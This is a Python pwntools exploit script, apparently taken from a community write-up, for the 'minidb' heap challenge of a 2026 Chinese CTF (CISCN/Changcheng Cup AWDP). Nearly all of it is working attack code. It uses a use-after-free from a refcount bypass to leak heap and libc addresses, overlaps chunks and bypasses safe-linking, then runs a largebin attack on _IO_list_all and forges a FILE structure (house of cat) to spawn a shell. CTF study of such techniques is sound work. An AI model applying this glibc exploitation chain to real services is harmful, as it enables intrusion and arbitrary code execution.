#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
minidb —— 第三届「长城杯」防护赛半决赛（2026-03-22）AWDP-Pwn

来源：先知社区 hellor《2026 CISCN&长城杯半决赛 AWDP-PWN》
      https://xz.aliyun.com/news/91900

作者原 exp 原样保留（修正了函数名 exec -> exec_，避免与内置冲突）。
用法：python exp.py   （需要 ./pwn 与对应 libc）

漏洞：
  1) 引用计数旁路——有一条分支不看引用数就直接 free => UAF
  2) free 后不清内容 => 信息残留，可直接 GET 泄 heap / libc

打法：
  程序无 edit，靠 MULTI/EXEC 事务预留指针 + CLONE 造成堆叠，间接改已 free 的块
  => safe-linking 绕过后 largebin attack 改 _IO_list_all => house of cat => system

防御：作者未给具体补丁（要求 <=5 字节等长改动）
"""

from pwn import *

context(log_level="debug", os="linux", arch="amd64")

pr = lambda x: success('\x1b[01;38;5;214m' + hex(x) + '\x1b[0m')
sl = lambda x: p.sendline(x)
s = lambda x: p.send(x)
rt = lambda x: p.recvuntil(x)
ru = lambda x: u64(p.recv(x).ljust(8, b'\x00'))
ri = lambda x: int(p.recv(x), 16)
it = lambda: p.interactive()

FILE = './pwn'
p = process(FILE)
elf = ELF(FILE)
libc = elf.libc

pie = 1


def dbg(*addrs):
    pay = ''
    if pie:
        for i in addrs:
            pay += 'b *$rebase( ' + str(i) + ')' + '\n'
    else:
        for i in addrs:
            pay += 'b *' + str(i) + '\n'
    gdb.attach(p, pay)


def set_content(key, value):
    rt("> ")
    sl(b"SET " + key)
    rt("Value> ")
    sl(value)


def get_content(key):
    rt("> ")
    sl(b"GET " + key)
    rt("VAL: ")


def clone(src_key, dest_key):
    rt("> ")
    sl(b"CLONE " + src_key + b' ' + dest_key)


def multi():
    rt("> ")
    sl(b"MULTI")


def exec_():
    rt("> ")
    sl(b"EXEC")


def abort():
    rt("> ")
    sl(b'ABORT')


def pwn():
    # 1) 泄 heap
    multi()
    set_content(b'a', b'a' * 0x4f0)
    set_content(b'a', b'a' * 0x500)
    multi()
    set_content(b'b', b'a' * 0x500)
    clone(b'b', b'c')
    set_content(b'b', b'a' * 0x500)
    set_content(b'd', b'a' * 0x510)
    get_content(b'c')
    heap = ru(6)
    pr(heap)
    exec_()
    set_content(b'a', b'a' * 0x510)

    # 2) 泄 libc
    set_content(b'e', b'a' * 0x960)
    get_content(b'c')
    libc.address = ru(6) - 0x21ace0
    pr(libc.address)

    # 3) 堆叠 + safe-linking
    key1 = (heap >> 12) + 1
    set_content(p8(110), b'a' * 0x500)
    multi()
    set_content(p8(111), b'a' * 0x500)
    clone(p8(111), p64(key1))
    clone(p8(111), p8(113))
    set_content(p8(111), b'a' * 0x100)
    exec_()
    set_content(p8(110), b'a' * 0x100)
    set_content(p8(114), b'a' * 0x500 + flat(0, 0x51, 0, 0))
    multi()
    set_content(p8(115), b'a' * 0x30)
    exec_()
    set_content(p8(115), b'a' * 0x100)
    multi()
    set_content(p64(key1), b'a' * 100)
    exec_()
    set_content(p8(114), b'a' * 0x100)

    target = ((heap + 0x19d0) >> 12) ^ (libc.sym["_IO_list_all"] - 0x10)
    set_content(p8(115), b'a' * 0x500 + flat(0, 0x51, target, 0))

    # 4) 伪造 _IO_FILE_plus -> house of cat
    fake_addr = heap + 0x1c40
    pay = flat({
        0x0: b"/bin/sh\0",
        0x8: p64(1),
        0x10: p64(0xdeadbeef),
        0x18: p64(libc.sym["system"]),
        0x88: p64(fake_addr + 0x30),
        0xa0: p64(fake_addr - 0x10),
        0xc0: p64(1),
        0xd0: p64(fake_addr),
        0xd8: p64(libc.sym["_IO_wfile_jumps"] + 0x30),
    }, filler=b'\0')

    set_content(p8(117), pay)
    set_content(p8(114), b'a' * 0x30)
    set_content(p8(110), flat(fake_addr) + b'a' * 0x28)

    rt("> ")
    sl("EXIT")
    it()


if __name__ == '__main__':
    pwn()
